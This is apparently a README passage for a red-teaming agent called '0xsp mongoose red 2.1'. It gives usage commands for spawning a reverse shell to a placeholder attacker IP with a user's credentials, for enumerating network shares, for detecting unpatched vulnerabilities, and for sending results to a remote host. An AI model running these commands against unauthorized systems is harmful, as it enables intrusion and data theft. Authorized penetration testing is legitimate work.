the newer version comes with different techniques and enhancement, and it is totally remastered from scratch to assist your pen-testing / red teaming operations. 

### run-as-user windows API weaponization 
this feature allows starting a reverse shell directly from the compromised machine using users'account credentials with ability to keep the current session active. 
```
agent.exe -r username password cmd.exe 
[+] trying to Spawn a shell ....!
[*] set RHOST >
remoteattackerip 
[*] set RPORT > 
remote port 
```

### local network enumeration and share hunting 

actually this feature give am accurate results in some tested environment, about sometimes firewalls will stop it from working, but it is very helpful to 
retrieve information about locally connected devices and available shares in AD or local network

```
agent.exe -nds 
```

### exploit detection enhancement 

a new technique has been added into 0xsp mongoose red 2.1, which will able to detect newer vulnerabilities by communicating into windows update API to assure if there are missing patches.

```
agent.exe -e 
[!] Loading exploit definitions inspection module
[!] Loading exploit checking engine
```
also, you can port any results into node js application via the following command 
```
agent.exe -e -o nodejsip -x password 
```



 
